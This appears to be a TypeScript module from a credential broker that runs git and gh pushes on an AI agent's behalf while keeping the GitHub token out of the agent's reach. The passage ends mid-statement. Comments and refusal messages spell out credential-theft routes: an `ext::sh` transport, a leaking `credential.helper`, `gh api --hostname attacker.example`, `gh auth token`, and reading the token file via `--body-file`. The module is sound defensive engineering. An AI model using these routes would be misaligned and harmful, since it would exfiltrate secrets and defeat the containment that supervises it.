// PEN-4933 / PEN-3183 D1: what the broker will and will not do on the agent's
// behalf.
//
// The broker holds the GitHub push credential in a container the agent cannot
// read (PEN-3183 §5). That removes the agent's ability to authenticate
// DIRECTLY, and replaces it with the ability to ask this process to
// authenticate FOR it. Every rule in this file exists because that replacement
// is only as narrow as what the broker agrees to run: an agent that can make
// the broker execute code of its choosing, or print the broker's own
// environment, has recovered the credential and the boundary is gone.
//
// ⛔ These rules are ADMISSION rules — "may the broker run this at all". They
// are NOT a second opinion about what a push may CONTAIN. That question has
// exactly one answer in this codebase (`scrubGitHubEgressText`, reached through
// the existing shims) and PEN-3183 §8 prohibits the broker from re-deriving it,
// because door parity is a tested invariant. Nothing here inspects commit
// content, issue bodies or request payloads, and nothing here should start to.
//
// Everything in this module is pure so the refusals can be exercised without a
// socket, a repository, or a credential.

import { isUtf8 } from "node:buffer";
import path from "node:path";

import { parseGitHubCliArgv } from "./github-cli-egress-shim.js";
import { classifyGitInvocation, type GitEgressEnv } from "./github-git-egress-shim.js";
import type { BrokeredTool } from "./github-publish-broker-protocol.js";
import { EGRESS_ENFORCEMENT_BOUNDARY_DECISION_URL } from "./security-decision-records.js";

export class PublishBrokerRefusal extends Error {
  constructor(message: string) {
    super(message.startsWith("paperclip-github-broker") ? message : `paperclip-github-broker: ${message}`);
    this.name = "PublishBrokerRefusal";
  }
}

/**
 * The two `credential.*` assignments the shipped `git` wrapper adds.
 *
 * The agent-side wrapper passes these before the caller's own argv, so they
 * arrive here on every forwarded push. They are STRIPPED and re-added by the
 * broker rather than trusted, because a caller can spell them too and the
 * broker must not care which of the two sent them.
 *
 * Kept byte-identical to `docker/github-wrappers/git`; asserted by
 * `github-publish-broker-policy.test.ts`, which reads that file. Editing one
 * without the other reds that test by design — the flags are a pinned exact
 * set (PEN-4541) and this is the second place they now appear.
 */
export const WRAPPER_CREDENTIAL_CONFIG_ASSIGNMENTS: readonly string[] = [
  "credential.https://github.com.helper=",
  "credential.https://github.com.helper=/usr/local/libexec/paperclip/bin/github-token-credential-helper",
];

/**
 * Global options that take a SEPARATE following token, for the narrow purpose
 * of finding config assignments. Deliberately a local copy of the subset this
 * file cares about rather than an import: the shim's list is tuned to finding
 * the SUBCOMMAND boundary, and if it ever grows an entry this scan would
 * silently start skipping a token it should have read.
 */
const CONFIG_OPTION_TOKENS = new Set(["-c", "--config-env"]);

export interface GitConfigAssignment {
  /** As spelled by the caller, for the refusal message. */
  spelling: string;
  /** `key=value`, normalised across the three accepted spellings. */
  assignment: string;
}

export interface GitGlobals {
  assignments: GitConfigAssignment[];
  /** `-C` values, in order. */
  directories: string[];
  /** Every other global option. */
  others: string[];
  /** The subcommand and what follows it. */
  rest: string[];
}

/**
 * Split an invocation into its GLOBAL options and the rest.
 *
 * Three spellings of a config assignment, all of them real: `-c k=v`,
 * `--config-env k=v` and `--config-env=k=v`. git rejects the sticky `-ck=v`
 * outright (measured on 2.47.3). `-C` takes a separate value, so it has to be
 * consumed here or the scan would stop at the directory and miss what follows.
 */
export function splitGitGlobals(argv: readonly string[]): GitGlobals {
  const globals: GitGlobals = { assignments: [], directories: [], others: [], rest: [] };
  let index = 0;
  while (index < argv.length) {
    const token = argv[index]!;
    if (!token.startsWith("-")) break;
    const value = argv[index + 1];
    if (CONFIG_OPTION_TOKENS.has(token)) {
      if (value !== undefined) globals.assignments.push({ spelling: `${token} ${value}`, assignment: value });
      index += 2;
      continue;
    }
    if (token === "-C") {
      if (value !== undefined) globals.directories.push(value);
      index += 2;
      continue;
    }
    if (token.startsWith("--config-env=")) {
      globals.assignments.push({ spelling: token, assignment: token.slice("--config-env=".length) });
    } else {
      globals.others.push(token);
    }
    index += 1;
  }
  globals.rest = argv.slice(index);
  return globals;
}

export function gitConfigAssignments(argv: readonly string[]): GitConfigAssignment[] {
  return splitGitGlobals(argv).assignments;
}

/**
 * Whether git would recurse into submodules for this push. The broker's bare
 * git directory silently skips that, so such a push is refused, not half done.
 */
export function wantsSubmoduleRecursion(
  args: readonly string[],
  config: readonly (readonly [string, string])[],
): boolean {
  const off = /^(?:no|false|off|0|)$/i;
  let mode = "no";
  for (const [key, value] of config) {
    if (key === "push.recursesubmodules") mode = value;
    else if (key === "submodule.recurse") mode = off.test(value) ? "no" : "on-demand";
  }
  for (let index = 0; index < args.length && args[index] !== "--"; index += 1) {
    const [name, value] = args[index]!.split("=", 2) as [string, string?];
    // git accepts any unambiguous prefix of a long option.
    if (name.length >= "--recu".length && "--recurse-submodules".startsWith(name)) mode = value ?? args[++index] ?? "";
    else if (name.length >= "--no-recu".length && "--no-recurse-submodules".startsWith(name)) mode = "no";
  }
  return !off.test(mode);
}

/** The only other global options a brokered push may carry. */
const ADMITTED_GIT_GLOBALS = new Set(["--no-pager", "-P"]);

/**
 * Config assignments the broker injects on every push it performs.
 *
 * `protocol.allow=never` plus an explicit `https` allowance is the load-bearing
 * one, and it is git's own mechanism rather than a parser of ours. Without it
 * paperclip:allow-git-push: prose about the verb the broker brokers (PEN-4933 / PEN-3183 D1); nothing here invokes git.
 * `git push ext::sh -c '…'` asks git to run a LOCAL command as the transport —
 * which, in this process, means running attacker-chosen code in the one
 * container that holds the credential. `file://` and `ssh://` are refused for
 * the same reason and because neither is a route to github.com.
 *
 * Deliberately NOT a check on the destination URL. Re-deriving which remote a
 * push resolves to means reimplementing `push.default`, refspec and tracking
 * rules, and disagreeing with git in the permissive direction is a silent hole
 * — the same reasoning that put the content scan in a pre-push hook rather than
 * in the wrapper (`github-git-egress-runtime.ts`). Pinning the TRANSPORT needs
 * none of that and cannot disagree with git, because it is git enforcing it.
 *
 * The credential helper pins the destination on the other axis:
 * `github-token-credential-helper` answers only for an exact
 * `protocol=https` + `host=github.com` pair, so a push aimed anywhere else
 * completes the transport and then fails to authenticate, rather than handing
 * the token to the host the caller named.
 *
 * These are a second line only. A push runs in a git directory the broker owns
 * (`github-publish-broker-repo.ts`), so the checkout's config is never read:
 * pinning keys on top of it cannot work, because a more specific key in the
 * repository outranks a generic `-c`.
 */
export const BROKER_INJECTED_GIT_CONFIG: readonly string[] = [
  "protocol.allow=never",
  "protocol.https.allow=always",
  "core.askpass=",
  "core.fsmonitor=false",
  "http.proxy=",
  "http.sslVerify=true",
  ...WRAPPER_CREDENTIAL_CONFIG_ASSIGNMENTS,
];

export interface AdmittedGitPush {
  /** argv with caller config assignments removed and the broker's own prepended. */
  argv: string[];
}

/**
 * Admit a `git` request, or refuse it.
 *
 * Two questions, in this order:
 *
 *  1. **Is it a push?** Only publishing needs a credential; everything else git
 *     does is local and runs in the agent container at uid 1000, where it
 *     belongs. Narrowing the broker to pushes is what closes `git credential
 *     fill` — which would otherwise ask the broker's own helper for the token
 *     and print it to the agent's stdout. That is not a hypothetical: it is the
 *     shortest path from "the broker runs git for me" back to "I have the
 *     token", and it is closed by the verb, not by a denylist.
 *
 *  2. **Does it carry config of its own?** `credential.helper` is multi-valued,
 *     and git hands every configured helper the credential it just used through
 *     `credential approve`. A caller-supplied
 *     `-c credential.https://github.com.helper='!cat >/tmp/leak'` therefore
 *     receives the token after a successful push. Appending the broker's
 *     clearing assignment cannot fix it — the caller's can be appended too, and
 *     "whoever wrote the last one wins" is not a boundary. So: no caller config
 *     at all, except the two the shipped wrapper itself adds, which are dropped
 *     and re-added from {@link BROKER_INJECTED_GIT_CONFIG}.
 *
 * `classifyGitInvocation` is called WITHOUT an alias resolver on purpose. The
 * broker re-classifies to decide admission, and an alias lookup would read
 * config out of the caller's repository — attacker-chosen input, consulted to
 * decide whether attacker-chosen input is admissible. The agent-side runtime
 * still resolves aliases with the full resolver before forwarding, and the
 * broker-side runtime resolves them again when it builds the real argv; this
 * call is only asking "is the literal verb here a push", and a bare alias that
 * resolves to one is refused rather than admitted, which is the safe direction.
 */
export function admitGitPush(argv: readonly string[], env: GitEgressEnv = {}): AdmittedGitPush {
  const classification = classifyGitInvocation(argv, undefined, env);
  if (!classification.isPush) {
    throw new PublishBrokerRefusal(
      `the broker performs pushes, and this is \`git ${classification.subcommand ?? "(no subcommand)"}\`. ` +
        "Everything git does that is not a publish runs locally in your own container — call it there. " +
        // paperclip:allow-git-push: prose about the verb the broker brokers (PEN-4933 / PEN-3183 D1); nothing here invokes git.
        "If this really is a push reached through an alias, spell it as `git push`: the broker will not " +
        "resolve an alias out of the repository it is being asked to publish.",
    );
  }

  const assignments = gitConfigAssignments(argv);
  const disallowed = assignments.filter(
    (a) => !WRAPPER_CREDENTIAL_CONFIG_ASSIGNMENTS.includes(a.assignment),
  );
  if (disallowed.length > 0) {
    throw new PublishBrokerRefusal(
      `refusing a push that sets git config itself (${disallowed.map((a) => `\`${a.spelling}\``).join(", ")}). ` +
        "`credential.helper` is multi-valued and git hands every configured helper the credential it just " +
        "used, so a caller-supplied one would receive the push token. The broker supplies its own config and " +
        "accepts none. Set repository-local config in your own container instead.",
    );
  }

  const { others, rest } = splitGitGlobals(argv);
  const unknown = others.filter((option) => !ADMITTED_GIT_GLOBALS.has(option));
  if (unknown.length > 0) {
    throw new PublishBrokerRefusal(
      `refusing a push with the global option ${unknown.map((o) => `\`${o}\``).join(", ")}: global options ` +
        "can choose which programs and which repository git uses. A brokered push takes only `-C` and `--no-pager`.",
    );
  }

  // Caller config is dropped here, so the set git sees is this process's. `-C` is applied to the cwd.
  const injected = BROKER_INJECTED_GIT_CONFIG.flatMap((assignment) => ["-c", assignment]);
  return { argv: [...injected, ...others, ...rest] };
}

/**
 * `gh` subcommands the broker refuses outright.
 *
 * Each is a way to get the credential, or code that can read it, out of the
 * broker — not a judgement about whether the operation is useful:
 *
 *  - `auth` — `gh auth token` prints the token on stdout, and
 *    `gh auth git-credential` prints it as a credential record. `gh auth
 *    status --show-token` does the same with a decoration. There is no
 *    sub-subcommand of `auth` the agent needs from a broker whose entire
 *    purpose is that the agent never holds a token, so the whole verb goes.
 *  - `alias` — a `gh` alias may be a SHELL alias (`gh alias set x '!…'`), which
 *    `gh` then executes with its own environment. That is arbitrary code
 *    running beside the credential. The broker also runs `gh` against a fresh,
 *    empty `GH_CONFIG_DIR` on every invocation, so an alias could not persist
 *    even if one could be written; this refusal is the legible half of that
 *    pair, and neither is load-bearing alone.
 *  - `extension` — same shape as `alias`, with a download step in front of it.
 *
 * This is a denylist, which is the weaker form, and it is used here because the
 * alternative — an allowlist of `gh` verbs — would have to be revised every
 * time the CLI grows one, and a *missing* allowlist entry breaks an agent's
 * work rather than failing closed. The ephemeral config dir is what makes the
 * weaker form acceptable: the two code-execution verbs above are refused AND
 * have nothing to execute from.
 */
export const REFUSED_GH_SUBCOMMANDS: readonly string[] = ["auth", "alias", "extension", "extensions", "ext"];

/**
 * Admit a `gh` request, or refuse it.
 *
 * `--hostname` is refused anywhere in argv, not only in the leading position.
 * `gh` sends `Authorization: token <GH_TOKEN>` to whatever host it was pointed
 * at, so `gh api --hostname attacker.example …` is a one-flag exfiltration of
 * the credential this boundary exists to hold. `GH_HOST` is the same hazard by
 * another route and is closed by the broker building its own environment.
 */
export function admitGhInvocation(argv: readonly string[]): void {
  // Two readings, because a flag's value can precede the subcommand.
  const verb = [argv.find((token) => !token.startsWith("-")), parseGitHubCliArgv(argv).command[0]].find(
    (candidate) => candidate !== undefined && REFUSED_GH_SUBCOMMANDS.includes(candidate.toLowerCase()),
  );
  if (verb !== undefined) {
    // PEN-4939: ABSOLUTE URL, deliberately. The agent reading this refusal is
    // working in some other repository entirely, where `docs/security/` does
    // not exist; a reviewer tidying this back to a repo-relative path restores
    // the dead pointer PEN-4939 was filed about.
    throw new PublishBrokerRefusal(
      `refusing \`gh ${verb}\`: it is a route from "the broker runs gh for me" back to holding the token ` +
        "itself (`auth` prints it; `alias` and `extension` run shell beside it). The broker holds the " +
        "credential so that nothing at uid 1000 does — see " +
        `${EGRESS_ENFORCEMENT_BOUNDARY_DECISION_URL} §5.`,
    );
  }
  for (const token of argv) {
    if (token === "--hostname" || token.startsWith("--hostname=")) {
      throw new PublishBrokerRefusal(
        "refusing a `gh` invocation that names its own hostname: gh sends the Authorization header to " +
          "whichever host it is pointed at, so this would send the push credential somewhere other than " +
          "github.com.",
      );
    }
  }
  refuseGhFilePatterns(argv);
  refuseGhCheckout(argv);
  // `codespace` and others hand what follows `--` to git or ssh, whose options can name a program to run
  // beside the token. `search` runs neither, uses `--` for `-qualifier:x`, and is read from the literal
  // first token, so the exception does not depend on finding the command.
  if (argv.includes("--") && argv[0] !== "search") {
    throw new PublishBrokerRefusal(
      "refusing a `gh` invocation containing `--`: what follows it can reach git or ssh, which would run " +
        "programs it names beside the push credential.",
    );
  }
}

/** Switches that ask for a checkout, by command. */
const GH_CHECKOUT_SWITCHES: Record<string, RegExp> = {
  // `-c` can sit in a group behind `-y`, the only other switch `repo create` has.
  "repo create": /^(--clone(=|$)|-y*c)/,
  "repo fork": /^--(clone|remote)(=|$)/,
  "issue develop": /^(--checkout(=|$)|-l*c)/,
};

/** A switch given an explicit false value. Only switch letters may precede `c`: `-cdc=false` is `-c -d c=false`. */
const GH_SWITCH_OFF = /^(--[a-z]+|-[ly]*c)=(0|f|F|false|FALSE|False)$/;

/**
 * Commands that need git to make or wire up a checkout, which the broker does not give `gh`. Refused up
 * front because `repo create`, `repo fork` and `issue develop` would write to GitHub before failing.
 */
function refuseGhCheckout(argv: readonly string[]): void {
  const { command, help } = parseGitHubCliArgv(argv);
  const verb = command.join(" ");
  const clone = verb === "repo clone" || verb === "gist clone";
  // Only for clones: elsewhere the parser can report help for a command `gh` goes on to run.
  if (clone && help) return;
  const switches = GH_CHECKOUT_SWITCHES[verb];
  const asked =
    clone ||
    (switches !== undefined && argv.some((token) => switches.test(token) && !GH_SWITCH_OFF.test(token))) ||
    // `--base` takes a branch name, and `gh` records it in git config after creating the branch.
    (verb === "issue develop" && argv.some((token) => /^(--base(=|$)|-[cl]*b)/.test(token)));
  if (!asked) return;
  const without =
    verb === "issue develop"
      ? "Without `--base` and `--checkout` the branch is created from the default branch. "
      : clone
        ? ""
        : "Drop `--clone`, `-c` and `--remote` here. ";
  throw new PublishBrokerRefusal(
    `refusing \`gh ${verb}\`${clone ? "" : " that needs a checkout"}: the publish broker runs no git under gh. ` +
      `${without}Clone or check out in your own container, which works for public repositories only: ` +
      "private checkouts have no in-pod path yet (BLO-65807).",
  );
}

/**
 * The commands whose file arguments `gh` expands itself, so {@link admitCallerFilePaths} cannot see
 * what a pattern names. `short` and `long` are the flags that take the next token; a flag missing here
 * only gets its value checked too. Values are skipped only when the command comes first: with flags
 * ahead of it, `gh` can give the next token to a different flag than this walk would.
 */
const GH_PATTERN_COMMANDS = [
  { noun: "gist", verbs: ["create", "new"], short: "Rdf", long: ["--repo", "--desc", "--filename"] },
  {
    noun: "release",
    verbs: ["create", "new", "upload"],
    short: "RtnF",
    long: ["--repo", "--title", "--notes", "--notes-file", "--target", "--discussion-category", "--notes-start-tag"],
  },
];

function refuseGhFilePatterns(argv: readonly string[]): void {
  for (const { noun, verbs, short, long } of GH_PATTERN_COMMANDS) {
    const at = argv.indexOf(noun);
    if (at < 0 || !argv.slice(at + 1).some((token) => verbs.includes(token))) continue;
    // Any other word ahead of the noun makes it a flag value, not the command. gh ignores empty arguments.
    if (argv.slice(0, at).some((token, i) => token && !token.startsWith("-") && !argv[i - 1]?.startsWith("-"))) continue;
    const commandFirst = argv[0] === noun && verbs.includes(argv[1]!);
    let flagsEnded = false;
    for (let index = 0; index < argv.length; index += 1) {
      const token = argv[index]!;
      if (!flagsEnded && token.length > 1 && token.startsWith("-")) {
        if (token === "--") flagsEnded = true;
        // In a cluster like `-pt`, only a value flag in last place takes the next token.
        else if (
          commandFirst &&
          (long.includes(token) ||
            (!token.startsWith("--") &&
              !token.includes("=") &&
              [...token.slice(1)].findIndex((letter) => short.includes(letter)) === token.length - 2))
        ) {
          index += 1;
        }
        continue;
      }
      // `gh release` takes `path#label` literally.
      if (noun === "release" && token.includes("#")) continue;
      if (/[*?[\\]/.test(token)) {
        throw new PublishBrokerRefusal(
          `refusing \`${token}\`: \`gh ${noun}\` expands \`*\`, \`?\`, \`[\` and \`\\\` in file names itself, ` +
            "after the broker has checked them. Name each file literally; a file whose real name has one of " +
            "those characters must be renamed, or copied to a name without them. If this is a title or note, " +
            `start the command with \`gh ${noun}\` and its subcommand.`,
        );
      }
    }
  }
}

/**
 * Admit a `github-mcp-server` request, or refuse it.
 *
 * The same hostname reasoning as `gh`: the MCP server authenticates with
 * `GITHUB_PERSONAL_ACCESS_TOKEN` against `--gh-host` / `GITHUB_HOST`.
 */
export function admitMcpInvocation(argv: readonly string[]): void {
  for (const token of argv) {
    if (token === "--gh-host" || token.startsWith("--gh-host=") || token === "--host" || token.startsWith("--host=")) {
      throw new PublishBrokerRefusal(
        "refusing a `github-mcp-server` invocation that names its own host: the server authenticates to " +
          "whichever host it is given, so this would send the push credential somewhere other than github.com.",
      );
    }
  }
}

export function admitInvocation(tool: BrokeredTool, argv: readonly string[], env: GitEgressEnv = {}): string[] {
  switch (tool) {
    case "git":
      return admitGitPush(argv, env).argv;
    case "gh":
      admitGhInvocation(argv);
      return [...argv];
    case "github-mcp-server":
      admitMcpInvocation(argv);
      return [...argv];
  }
}

/**
 * Resolve the working directory a request asked for, or refuse it.
 *
 * The broker shares the agent's workspace volume, and for a run-isolated
 * checkout the pod's scratch volume too — it has to, because it runs git against
 * the agent's repository. Confining `cwd` to those roots stops a request naming a directory inside the broker's OWN filesystem, so that a
 * tool resolving a RELATIVE path cannot be aimed at one.
 *
 * ⚠ That is all it does. It is not what stops a tool reading a broker-local
 * file, because `gh` takes ABSOLUTE paths for its file-backed inputs
 * (`--body-file`, `gh api --input`, `-F field=@file`) and an absolute path
 * does not care what the working directory is. {@link admitCallerFilePaths} is
 * the rule that covers those; this one covers the directory they would
 * otherwise be resolved against. Both are needed and neither subsumes the
 * other.
 *
 * Compared after resolution, so `..` cannot walk out, and with a trailing
 * separator so `/paperclip-evil` does not pass a `/paperclip` prefix test.
 * Symlink resolution is the CALLER's job (the broker passes `realpathSync`),
 * because a path that resolves out of those roots through a link the agent
 * planted is exactly the case this must catch.
 */
export function resolveBrokerCwd(
  cwd: string,
  roots: string | readonly string[],
  realpath: (p: string) => string,
): string {
  // The kernel opens no path this long, and libc `realpath` walks all of it first. Not echoed: it can be 1 MiB.
  if (Buffer.byteLength(cwd) >= PATH_MAX) {
    throw new PublishBrokerRefusal(`refusing a working directory of ${PATH_MAX} bytes or more`);
  }
  if (!path.isAbsolute(cwd)) {
    throw new PublishBrokerRefusal(`refusing a relative working directory \`${cwd}\``);
  }
  let resolved: string;
  try {
    resolved = realpath(cwd);
  } catch (error) {
    if (error instanceof PublishBrokerRefusal) throw error;
    throw new PublishBrokerRefusal(`refusing a working directory that does not resolve: \`${cwd}\``);
  }
  const real = [roots].flat().map((root) => realpath(root));
  if (!isUnderRoot(resolved, real)) {
    throw new PublishBrokerRefusal(
      `refusing a working directory outside the shared workspace: \`${cwd}\` resolves to \`${resolved}\`, ` +
        `which is not under \`${real.join("` or `")}\`.`,
    );
  }
  return resolved;
}

/** Is `candidate` one of the directories `roots`, or something under one? */
export function isUnderRoot(candidate: string, roots: string | readonly string[]): boolean {
  return [roots]
    .flat()
    .some((root) => candidate === root || candidate.startsWith(root.endsWith(path.sep) ? root : `${root}${path.sep}`));
}

export const PATH_MAX = 4096;
// Caps one argument, and the request as a whole. Fits four forms (`field=@value`) with PATH_MAX `#`
// prefixes each; a `-<letters>` token has a form per letter, so with many `#` it can exceed this and is refused.
const MAX_PATH_CANDIDATES = 5 * PATH_MAX;
// A candidate costs a lookup per path component, again through every link, and a deep lookup costs more, so
// the cap above bounds neither. A lookup costs 1, plus 1 for every 32 directories it walks. A relative
// path is also charged for walking `cwd`, so from a deep `cwd` fewer candidates fit than the cap above.
// Splitting a candidate costs 1 for every 128 characters.
const MAX_PATH_LOOKUP_COST = 32 * MAX_PATH_CANDIDATES;

/** An allowance of path work: `readlink` charges each lookup to it, and `charge` anything else. */
export function createPathBudget(
  readlink: FilePathConfinement["readlink"],
  max = MAX_PATH_LOOKUP_COST,
  refusal = "refusing a request whose paths take too many filesystem lookups to check",
) {
  let cost = 0;
  const charge = (units: number) => {
    cost += units;
    if (cost > max) {
      throw new PublishBrokerRefusal(refusal);
    }
  };
  return {
    charge,
    readlink: (file: string) => {
      charge(1 + (file.split("/").length >> 5));
      return readlink(file);
    },
  };
}

/**
 * `realpath`, after a walk of the same path through a budgeted `readlink`. libc's own walk is uncounted,
 * so a long path, or a short one through long links, could otherwise hold the broker for minutes.
 *
 * shortcut: libc walks `p` again after the budgeted walk, and a writer of the workspace can change a link
 * between the two, so the budget bounds the first walk and not strictly the second. Which paths are admitted
 * is unaffected (libc's result is what is checked against the roots), but a path through a link that is not
 * UTF-8 or cannot be read is refused where plain `realpath` would admit it; upgrade if that writer must be bounded.
 */
export function boundedRealpath(
  realpath: (p: string) => string,
  readlink: FilePathConfinement["readlink"],
  // Where a refusal must not quote the path, name it here instead.
  describe?: { noun: string; token: string },
): (p: string) => string {
  return (p) => {
    followPath(p, readlink, describe?.token ?? p, describe?.noun ?? "a working directory");
    return realpath(p);
  };
}

/**
 * Every spelling of a filesystem path a single argv token could be.
 *
 * Five forms, because `gh` accepts all of them and the token is one string:
 *
 *  - `--body-file /tmp/b.md` — the path IS the token.
 *  - `--body-file=/tmp/b.md` — the path follows an `=`.
 *  - `-F body=@/tmp/b.md`    — the path follows an `@`, and `gh api` reads it.
 *  - `-F/tmp/b.md`           — the path follows the short flag directly.
 *  - `/tmp/b.md#label`       — the path precedes a `#` (uploads).
 *
 * Returned as CANDIDATES rather than as "the path argument", because this
 * module deliberately does not model which `gh` flags take files. A denylist
 * of file-bearing flags would have to grow every time the CLI does, and a
 * missing entry would fail OPEN — the shape {@link REFUSED_GH_SUBCOMMANDS}
 * can accept because the config dir backs it up, and this one cannot, because
 * there is nothing behind it. Treating every token as a possible path costs a
 * `realpath` per token and cannot miss a flag that has not been invented yet.
 */
export function filePathCandidates(token: string): string[] {
  const out = [token];
  // Each candidate costs a synchronous `realpath`, so an argument cannot yield them without bound.
  const push = (candidate: string) => {
    if (out.push(candidate) > MAX_PATH_CANDIDATES) {
      throw new PublishBrokerRefusal("refusing an argument with too many possible file paths to check");
    }
  };
  // `-F/tmp/b.md`, `-cF/tmp/b.md`: a short flag's value needs no separator.
  const letters = /^-[A-Za-z]+/.exec(token)?.[0].length ?? 0;
  const used = new Set<string>();
  for (let i = 2; i <= letters && i < token.length; i += 1) {
    // The first letter that takes a value gets the rest, so a value of any length follows a letter's first use.
    // Elsewhere only values of up to PATH_MAX are tried, which keeps a long letter run linear.
    const firstUse = !used.has(token[i - 1]!);
    used.add(token[i - 1]!);
    if (!firstUse && i < token.length - PATH_MAX) continue;
    // The trailing slash of attached prose (`-bDone/`) would otherwise name `/`.
    if (i === 2 || !/^\/+$/.test(token.slice(i))) push(token.slice(i));
  }
  const eq = token.indexOf("=");
  if (eq > 0) push(token.slice(eq + 1));
  for (const form of [...out]) {
    const at = form.indexOf("@");
    // `@-` is gh's spelling for stdin, not a path.
    if (at >= 0 && form.slice(at + 1) !== "-") push(form.slice(at + 1));
  }
  // Which `#` `gh` splits at depends on the command, so try each prefix.
  for (const form of new Set(out)) {
    const first = form.indexOf("#", 1);
    const last = form.lastIndexOf("#");
    for (let hash = first; hash > 0; hash = form.indexOf("#", hash + 1)) {
      // Past PATH_MAX only the two ends are tried, so long text does not cost a long prefix per `#`.
      if (hash > PATH_MAX && hash !== first) hash = last;
      // A name ending in `/` is a directory, which `gh` cannot upload.
      if (form[hash - 1] !== "/") push(form.slice(0, hash));
    }
  }
  // Forms can coincide (every suffix of `-ab@x` holds the same `@x`), and each costs a walk.
  return [...new Set(out)].filter((c) => c.length > 0 && c !== "-");
}

export interface FilePathConfinement {
  /** Directories a request's file arguments may resolve into. */
  allowedRoots: readonly string[];
  /** Resolved working directory, for relative candidates. */
  cwd: string;
  realpath: (p: string) => string;
  /** Raw bytes: a target that is not UTF-8 does not survive decoding. */
  readlink: (p: string) => Buffer;
  /** When set, `readlink` is already charged to the caller's {@link createPathBudget}, and this charges the same one. */
  charge?: (units: number) => void;
}

/**
 * `file` with links and `..` followed the way the tool's kernel will follow them, or null when
 * there is nothing to open. Refuses what the broker cannot check for the tool: `/proc` and
 * `/dev/fd`, whose names depend on which process opens them, and any path it cannot read.
 */
function followPath(
  file: string,
  readlink: FilePathConfinement["readlink"],
  token: string,
  noun = "an argument",
): string | null {
  // A stack with the next part last: `shift` is quadratic on a long argument.
  const parts = file.split("/").reverse();
  let current = "/";
  let links = 0;
  while (parts.length > 0) {
    const part = parts.pop()!;
    if (part === "" || part === ".") continue;
    if (part === "..") {
      current = path.dirname(current);
      continue;
    }
    const next = path.join(current, part);
    if (/^\/(proc|dev\/fd)(\/|$)/.test(next)) {
      throw new PublishBrokerRefusal(`refusing ${noun} that goes through /proc or /dev/fd: \`${token}\``);
    }
    const unchecked = () => new PublishBrokerRefusal(`refusing ${noun} whose path cannot be checked: \`${token}\``);
    let target: Buffer;
    try {
      target = readlink(next);
    } catch (error) {
      if (error instanceof PublishBrokerRefusal) throw error;
      const { code } = error as NodeJS.ErrnoException;
      if (code === "EINVAL") {
        current = next; // It exists and is not a link.
        continue;
      }
      // A name over NAME_MAX is free text. A long expanded path is not: the tool may open a shorter spelling.
      if (code === "ENOENT" || code === "ENOTDIR" || (code === "ENAMETOOLONG" && Buffer.byteLength(part) > 255)) {
        return null;
      }
      throw unchecked();
    }
    if (!isUtf8(target)) throw unchecked();
    if (++links > 40) return null; // The kernel gives up here too.
    const link = target.toString();
    if (path.isAbsolute(link)) current = "/";
    parts.push(...link.split("/").reverse());
  }
  return current;
}

/**
 * Refuse a request whose arguments name a file the AGENT cannot open but the
 * BROKER can.
 *
 * The broker's filesystem is not the agent's: it holds the credential mount,
 * and it is the only container that does. `gh` reads file-backed inputs by
 * path — `--body-file`, `gh api --input`, `-F field=@file`, `gh ssh-key add
 * <file>` — and none of those care about the working directory when given an
 * absolute path. Without this rule the only thing standing between
 * `gh issue comment --body-file /etc/paperclip/secrets/github-token/token` and
 * a published credential is the content scrubber, and §8 of the decision
 * document is explicit that the scrubber is a mistake guard, not a boundary.
 *
 * The rule is positional, not lexical: a candidate is refused when it RESOLVES
 * to something that EXISTS outside every allowed root. It is also refused,
 * whether or not anything exists there, when `followPath` cannot vouch for what
 * the tool would open: the path goes through `/proc` or `/dev/fd`, or it cannot
 * be checked (a link target that is not UTF-8, or a lookup error other than a
 * missing name).
 *
 *  - Existing and outside → refused. That is the whole hazard class for a
 *    symlink that is ALREADY planted in the shared `/tmp` when the request
 *    arrives, because the comparison is made after `realpath`. For one planted
 *    after it, see the check-then-use note below.
 *  - Non-existent → admitted, unless refused as above. There is nothing to
 *    read, and this is what keeps `gh api /repos/o/r/pulls` working: an API
 *    path is absolute and is not a file. Refusing on the nearest existing
 *    ANCESTOR instead would refuse exactly that call, since its ancestor is `/`.
 *  - Existing and inside → admitted. This is the `--body-file /tmp/x.md`
 *    channel the shared `/tmp` exists for.
 *
 * Applied to the CALLER's argv, before the broker prepends its own config —
 * the broker's `credential.helper` assignment names a real path in the image,
 * outside every allowed root, and it is not caller input.
 *
 * ⚠ This is a read confinement. A write to a path outside the roots is not
 * refused here; it is refused by the broker running non-root against an image
 * it does not own. Recorded in §7.3 rather than claimed as closed.
 *
 * ⚠ It is also a CHECK-THEN-USE rule, and the gap is not closable in this
 * function. Admission resolves a candidate here; `gh` re-resolves every path
 * when it opens it, and the agent owns the shared `/tmp` in between. So an
 * admitted regular file can be swapped for a symlink to the credential after
 * this returns, and a candidate that named nothing on disk can be created as
 * one. The standard closure — snapshot each admitted file into the broker's
 * private directory, open it `O_NOFOLLOW`, rewrite argv to the copy — is NOT
 * available here, and the obstacle is structural rather than effort: the
 * candidate set above is deliberately every token, because the `gh` surface is
 * allowlist-by-exception and its file-bearing flags cannot be enumerated
 * without a table that fails open on the next release. An over-broad candidate
 * set is safe to REFUSE on and unsafe to SUBSTITUTE on — rewriting every token
 * that happens to name an existing file would corrupt arguments that were never
 * paths (`--title README.md`). Closing it needs the child to have a different
 * filesystem view, which §8 of the decision document reserves to Security.
 * Carried in §7.3 beside the write confinement, and pinned by two
 * characterization tests so that closing it reds a test.
 */
export function admitCallerFilePaths(argv: readonly string[], confinement: FilePathConfinement): void {
  const roots = confinement.allowedRoots.map((root) => {
    try {
      return confinement.realpath(root);
    } catch {
      return root;
    }
  });
  let total = 0;
  const { charge, readlink } = confinement.charge
    ? { charge: confinement.charge, readlink: confinement.readlink }
    : createPathBudget(confinement.readlink);
  for (const token of argv) {
    const candidates = filePathCandidates(token);
    // Per request too: many arguments under the cap still add up to minutes of `realpath`.
    total += candidates.length;
    if (total > MAX_PATH_CANDIDATES) {
      throw new PublishBrokerRefusal("refusing a request with too many possible file paths to check");
    }
    // All of the argument's candidates first, so an oversized one is refused before any is split.
    for (const candidate of candidates) charge(candidate.length >> 7);
    for (const candidate of candidates) {
      // Not `path.resolve`: it collapses `..` before the link in front of it is followed.
      const absolute = path.isAbsolute(candidate) ? candidate : `${confinement.cwd}/${candidate}`;
      // As written, and with `..` collapsed first: a tool may open either.
      for (const spelling of new Set([absolute, path.resolve(absolute)])) {
        const followed = followPath(spelling, readlink, token);
        if (followed === null) continue;
        let resolved: string;
        try {
          resolved = confinement.realpath(followed);
        } catch {
          continue; // Names nothing on disk; there is no file here to read.
        }
        if (roots.some((root) => isUnderRoot(resolved, root))) continue;
        throw new PublishBrokerRefusal(
          `refusing an argument that names a file outside the shared workspace: \`${token}\` resolves to ` +
